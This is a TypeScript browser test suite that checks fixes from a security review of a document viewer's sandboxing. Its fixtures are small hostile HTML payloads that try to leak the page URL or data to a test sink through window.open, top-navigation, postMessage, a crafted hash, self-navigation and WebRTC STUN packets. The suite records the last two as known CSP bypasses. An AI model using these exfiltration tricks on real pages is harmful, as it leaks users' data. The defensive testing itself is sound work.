// SPDX-License-Identifier: AGPL-3.0-or-later
// Copyright (c) 2026 Atacama <contact@atacama.tech>

// Independent security review of /view (2026-10-01), browser half: findings 2, 3, 10.
//
// Local documents lose allow-popups; external Markdown links open through the mesh; a crafted
// `#web:https://...` hash opens nothing. The two channels CSP cannot close (the frame navigating
// itself, WebRTC) are known defects: if a browser ever closes one, the test fails and must be
// updated to expect the closed channel.
// Replaces tests/browser/test_view_review_browser.py. Needs MESH_CHROMIUM and MESH_PTYHOST_CMD.
import assert from 'node:assert/strict';
import dgram from 'node:dgram';
import {afterEach, beforeEach, describe, test} from 'node:test';
import type {Page} from 'playwright-core';
import {Batch0Mesh, Sink, reportDoc, skip, writeDoc, type DialogPage} from './browser-fixtures/batch0-harness.ts';

declare const panes: unknown[];
declare function openWeb(target: string): void;

describe('view review in the browser', {skip}, () => {
  let mesh: Batch0Mesh;
  let page: DialogPage;
  let sink: Sink;
  let home: string;
  beforeEach(async () => {
    mesh = new Batch0Mesh();
    await mesh.start();
    sink = await new Sink().start();
    home = mesh.homeDir();
    page = await mesh.page();
  });
  afterEach(async () => { await mesh.stop(); await sink.stop(); });

  const html = (name: string, body: string): string => writeDoc(home, `review/${name}.html`,
    `<!doctype html><html><body><p id='ready'>ready</p>${body}</body></html>`);

  async function openMesh(): Promise<void> {
    await mesh.signInContext(page.context());
    const response = await page.goto(`${mesh.base}/`);
    assert.equal(response?.status(), 200);
    await page.waitForFunction(() => typeof openWeb === 'function' && panes.length > 0);
  }

  async function showInPanel(doc: string): Promise<void> {
    await openMesh();
    await page.evaluate(target => openWeb(target), doc);
    await page.locator('iframe.web:not([hidden])').waitFor();
  }

  // ---------------------------------------------------------------- finding 2: no popups

  test('a top-level document cannot open a window', async () => {
    const doc = html('open', `<script>window.open('${sink.origin}/leak?u=' + encodeURIComponent(location.href));</script>`);
    await page.goto(await mesh.viewUrl(doc));
    await sink.assertUntouched();
    assert.equal(page.context().pages().length, 1);
  });

  test('a panel document cannot open a window', async () => {
    const doc = html('open-panel', `<script>window.open('${sink.origin}/leak');</script>`);
    await showInPanel(doc);
    await sink.assertUntouched();
    assert.equal(page.context().pages().length, 1);
  });

  test('a panel document cannot navigate the mesh', async () => {
    const doc = html('top', `<script>try { top.location = '${sink.origin}/top'; } catch (e) {}</script>`);
    await showInPanel(doc);
    await sink.assertUntouched();
    assert.ok(page.url().startsWith(mesh.base));
  });

  test('markdown external link opens a tab through the mesh', async () => {
    const md = writeDoc(home, 'review/links.md', `[ext](${sink.origin}/ext)\n`);
    await showInPanel(md);
    const link = page.frameLocator('iframe.web:not([hidden])').locator('#doc a');
    const [tab] = await Promise.all([page.context().waitForEvent('page'), link.click()]);
    await tab.waitForLoadState();
    assert.equal(tab.url(), `${sink.origin}/ext`);
    assert.equal(await tab.evaluate(() => window.opener), null);
    assert.ok(page.url().startsWith(mesh.base));
    assert.ok((await page.locator('iframe.web:not([hidden])').getAttribute('src'))!.includes('/view/'));
  });

  test('only a markdown pane may ask the mesh to open a tab', async () => {
    const doc = html('ask', `<button id='go' onclick="parent.postMessage({smesh: 'open', url: '${sink.origin}/ask'}, '*')">go</button>`);
    await showInPanel(doc);
    await page.frameLocator('iframe.web:not([hidden])').locator('#go').click();
    await sink.assertUntouched();
    assert.equal(page.context().pages().length, 1);
  });

  // ---------------------------------------------------------------- finding 10: hash restore

  test('a crafted hash does not open an external site', async () => {
    await openMesh();
    await page.goto(`${mesh.base}/#${encodeURIComponent(`web:${sink.origin}/hash`)}`);
    await page.reload();
    await page.waitForFunction(() => panes.length > 0);
    await sink.assertUntouched();
    const srcs = await page.locator('iframe.web').evaluateAll(frames => frames.map(frame => (frame as HTMLIFrameElement).src));
    assert.deepEqual(srcs.filter(src => src.startsWith(sink.origin)), []);
  });

  test('a local document in the hash is restored', async () => {
    const doc = reportDoc(home);
    await openMesh();
    await page.goto(`${mesh.base}/#${encodeURIComponent(`web:${doc}`)}`);
    await page.reload();
    await page.waitForFunction(() => [...document.querySelectorAll('iframe.web')]
      .some(frame => new URL((frame as HTMLIFrameElement).src, location.href).pathname.endsWith('/report.html')));
  });

  // ---------------------------------------------------------------- residual channels (R2)
  // Strict known defects: the Python originals were xfail(strict, raises=KnownDefect). These assert
  // that the channel is still open, so they fail when a browser closes it and must then be flipped.

  test('known defect: a document can still send its URL by navigating (CSP cannot stop a frame navigating itself)', async () => {
    const doc = html('nav', `<script>location = '${sink.origin}/nav?u=' + encodeURIComponent(location.href);</script>`);
    await page.goto(await mesh.viewUrl(doc));
    await new Promise(resolve => setTimeout(resolve, 1000));
    assert.notDeepEqual(sink.hits, [], 'the channel is closed: update this test to expect it closed');
  });

  test('known defect: a document can still send data over WebRTC (Chromium applies no CSP to WebRTC)', async () => {
    const udp = dgram.createSocket('udp4');
    const packets: Buffer[] = [];
    udp.on('message', message => packets.push(message));
    await new Promise<void>(resolve => udp.bind(0, '127.0.0.1', resolve));
    try {
      const {port} = udp.address();
      const doc = html('rtc', `<script>const pc = new RTCPeerConnection({iceServers: [{urls: 'stun:127.0.0.1:${port}'}]}); pc.createDataChannel('x');`
        + 'pc.createOffer().then((o) => pc.setLocalDescription(o));</script>');
      await page.goto(await mesh.viewUrl(doc));
      for (let i = 0; i < 30; i++) await new Promise(resolve => setTimeout(resolve, 100));
      assert.ok(packets.length > 0, 'the channel is closed: update this test to expect it closed');
    } finally {
      udp.close();
    }
  });
});
